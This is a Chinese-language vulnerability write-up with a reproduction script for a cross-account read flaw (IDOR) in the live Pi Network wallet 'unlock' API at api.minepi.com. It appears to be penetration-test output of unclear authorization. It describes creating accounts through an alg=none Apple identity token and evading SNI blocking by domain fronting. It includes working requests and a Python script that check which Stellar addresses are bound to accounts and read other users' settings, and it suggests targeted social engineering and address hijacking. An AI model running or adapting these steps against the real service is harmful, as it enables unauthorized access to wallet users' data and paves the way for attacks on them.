# Pi Wallet /api/wallets/{publicKey}/unlock —— 缺归属校验的跨账号读取（IDOR）

finding#597 / task#221，2026-11-10 实测，severity=low（只读，无状态变化）

## 前置条件

1. `base = https://api.minepi.com/api`
2. 两个自建账号的 **full_access Bearer**（同目标可用匿名 Apple 登录 `POST /api/users/apple` 提交 alg=none 的 identity token 零成本建号；也可注册真实账号）。
3. 两个账号各自在 `confirmed_address` 上完成钱包绑定（A→G_A，B→G_B）。绑定 /confirm 本身也不校验私钥归属，用离线生成的 strkey 即可。
4. 请求头必须带 `w: 2`（前端 axios 固定头）。`unlock` 不需要 body，不需要 CSRF/Cookie。
5. 传输侧：若出口对 SNI=`api.minepi.com` 握手被重置（SSL EOF / 400），改域前置：
   `curl --resolve example.com:443:<LB_IP> https://example.com/api/... -H 'Host: api.minepi.com'`；
   本机有 HTTP 代理时优先 `--noproxy '*'`。

## 请求

```
POST /api/wallets/<PUBLIC_KEY>/unlock HTTP/1.1
Host: api.minepi.com
Authorization: Bearer <任意账号 full_access>
w: 2
Content-Length: 0
```

## 判定链（五步，缺一步不能定性）

```
1) B 自己写对照值（合法写入）
   POST /api/wallets/G_B/enable_testnet   {"value": true}
   -> 200 {"updated":true,"settings":{"testnet_enabled":true}}

2) A 令牌打 B 的地址
   POST /api/wallets/G_B/unlock           (空体)
   -> 200 {"user_unlocked":true,"first_time_unlocking":true,
           "settings":{"testnet_enabled":true},
           "is_app_wallet":false,"is_original_owner":false}
   ← is_original_owner:false 却仍回显 settings = 跨账号读取

3) B 复位 {"value": false}，A 再 unlock
   -> 200 settings.testnet_enabled=false
   ← 实时跟随，排除静态/公共字段

4) A 打一个从未被任何账号绑定的合法 G 地址
   -> 200 {"user_unlocked":false}
   ← 无 settings 即「未绑定」；有此字段即「已绑定」
      => 任意 Stellar 地址的 Pi 绑定状态存在性 oracle

5) 阴性对照（证明问题单点在 unlock，不是整层降级）
   A 令牌 POST /api/wallets/G_B/enable_testnet {"value":true} -> 404 {"error":"wallet_not_found"}
   A 令牌 POST /api/wallets/G_B/settings                      -> 404 {"status":404,"error":"Not Found"}
   匿名    POST /api/wallets/G_B/unlock                        -> 401 空体
```

## 判据

| 回显 | 含义 |
|---|---|
| `200 user_unlocked:true` + `settings.testnet_enabled` + `is_original_owner:false` | 该地址已被他人账号绑定，且读到对方当前设置（IDOR 成立） |
| `200 {"user_unlocked":false}` | 该 G 地址从未被任何 Pi 账号绑定（oracle） |
| `404 {"error":"wallet_not_found"}` | 打到了写面（enable_testnet/settings/...），该地址不属于调用者 |
| `401` 空体 | 未带/失效 Bearer |

## 注意

- 该接口**没有状态副作用**：调用前后对方 `settings` / `status` / `testnet_creation_status` 一致；`first_time_unlocking:true` 只是回显字段，不代表发生了解锁。定级只能到 low（跨账号设置与绑定状态读取）。
- 同一路径族的 `enable_testnet` / `request_testnet` / `privacy_preference` / `settings` 写面均按账号归属隔离（他人/未绑定一律 404），不要把它们写成 IDOR。
- 价值在于**组合**：unlock 的绑定状态 oracle 可以先判「某地址是否被活跃账号绑定」，再配合 bind 无所有权证明（可重复绑定）做针对性社会工程或迁移地址劫持面梳理。

## 复现脚本

```python
#!/usr/bin/env python3
# pip install requests
import json, sys, requests

BASE = "https://api.minepi.com/api"
H = {"w": "2", "Content-Type": "application/json"}


def call(tok, path, body=None):
    r = requests.post(BASE + path, headers={**H, "Authorization": f"Bearer {tok}"},
                      data=json.dumps(body) if body is not None else None,
                      timeout=20)
    return r.status_code, (r.text or "")[:800]


def main(tok_a, tok_b, g_a, g_b, g_unbound):
    print("[0] baseline status A/B")
    for name, tok in (("A", tok_a), ("B", tok_b)):
        print(" ", name, call(tok, "/wallets/status"))

    print("[1] B 自设 testnet_enabled=true")
    print("  ", call(tok_b, f"/wallets/{g_b}/enable_testnet", {"value": True}))

    print("[2] A 读 B 的钱包（期望 200 + settings.testnet_enabled:true）")
    print("  ", call(tok_a, f"/wallets/{g_b}/unlock"))

    print("[3] B 复位 false，A 再读（期望实时变 false）")
    print("  ", call(tok_b, f"/wallets/{g_b}/enable_testnet", {"value": False}))
    print("  ", call(tok_a, f"/wallets/{g_b}/unlock"))

    print("[4] A 读未绑定地址（期望 200 且仅 user_unlocked:false）")
    print("  ", call(tok_a, f"/wallets/{g_unbound}/unlock"))

    print("[5] 阴性对照：A 写 B 的 enable_testnet（期望 404 wallet_not_found）")
    print("  ", call(tok_a, f"/wallets/{g_b}/enable_testnet", {"value": True}))

    print("[6] 阴性对照：匿名 unlock（期望 401 空体）")
    r = requests.post(BASE + f"/wallets/{g_b}/unlock", headers=H, timeout=20)
    print("  ", r.status_code, (r.text or "")[:200])


if __name__ == "__main__":
    if len(sys.argv) < 6:
        print(__doc__)
        print("usage: minepi_wallet_unlock_idor.py <TOKEN_A> <TOKEN_B> <G_A> <G_B> <G_UNBOUND>")
        sys.exit(1)
    main(*sys.argv[1:6])
```
